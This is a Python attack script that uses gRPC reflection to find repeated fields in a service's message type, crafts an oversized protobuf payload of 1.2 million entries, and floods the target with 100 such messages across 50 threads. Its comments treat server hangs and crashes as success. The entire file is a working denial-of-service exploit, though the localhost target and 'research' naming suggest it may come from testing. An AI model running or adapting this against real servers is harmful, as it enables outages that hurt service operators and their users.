import grpc
import service_pb2
import service_pb2_grpc
from google.protobuf.descriptor_pool import DescriptorPool
from grpc_reflection.v1alpha.proto_reflection_descriptor_database import ProtoReflectionDescriptorDatabase
import concurrent.futures
import time

# --- CONFIGURATION ---
TARGET_ADDR = 'localhost:50051'
CONCURRENT_BOMBS = 50  
TOTAL_ATTACKS = 100     
ENTRIES_COUNT = 1200000
ENTRY_SIZE = 1

def get_repeated_tags(channel):
    db = ProtoReflectionDescriptorDatabase(channel)
    pool = DescriptorPool(db)
    desc = pool.FindMessageTypeByName('research.LogRequest')
    return [(f.name, f.number) for f in desc.fields if f.label == f.LABEL_REPEATED]

def encode_varint(value):
    res = bytearray()
    while value >= 0x80:
        res.append((value & 0x7f) | 0x80)
        value >>= 7
    res.append(value)
    return res

def craft_bomb_message(tag, count, entry_size):
    payload = bytearray()
    key = (tag << 3) | 2
    key_bytes = encode_varint(key)
    data = ("B" * entry_size).encode()
    len_bytes = encode_varint(len(data))
    single_entry = key_bytes + len_bytes + data
    
    print(f"[*] Pre-calculating binary payload ({count} entries)...")
    for _ in range(count):
        payload.extend(single_entry)
    
    msg = service_pb2.LogRequest()
    msg.ParseFromString(bytes(payload))
    return msg

def attack_worker(worker_id, stub, message):
    try:
        # Added a 10s timeout. If the server is bogged down, 
        # the thread should release and try again.
        stub.SendLogs(message, timeout=10)
        print(f"[+] Bomb {worker_id} processed.")
    except grpc.RpcError as e:
        # If we see 'Deadline Exceeded', the server is hanging (Success!)
        # If we see 'Unavailable', the server crashed (Double Success!)
        print(f"[-] Bomb {worker_id} failed: {e.code()}")

def run_research_assault():

    with grpc.insecure_channel(TARGET_ADDR) as channel:
        print(f"[*] Reconnaissance on {TARGET_ADDR}...")
        targets = get_repeated_tags(channel)
        tag_to_bomb = targets[0][1]
        
        attack_msg = craft_bomb_message(tag=tag_to_bomb, count=ENTRIES_COUNT, entry_size=ENTRY_SIZE)
        stub = service_pb2_grpc.BombServiceStub(channel)

        print(f"[*] Launching Assault: {CONCURRENT_BOMBS} threads, {TOTAL_ATTACKS} total bombs...")
        start_assault = time.time()
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=CONCURRENT_BOMBS) as executor:
            futures = [executor.submit(attack_worker, i, stub, attack_msg) for i in range(TOTAL_ATTACKS)]
            concurrent.futures.wait(futures)

    print(f"[!] Assault finished in {time.time() - start_assault:.2f} seconds.")

if __name__ == '__main__':
    run_research_assault()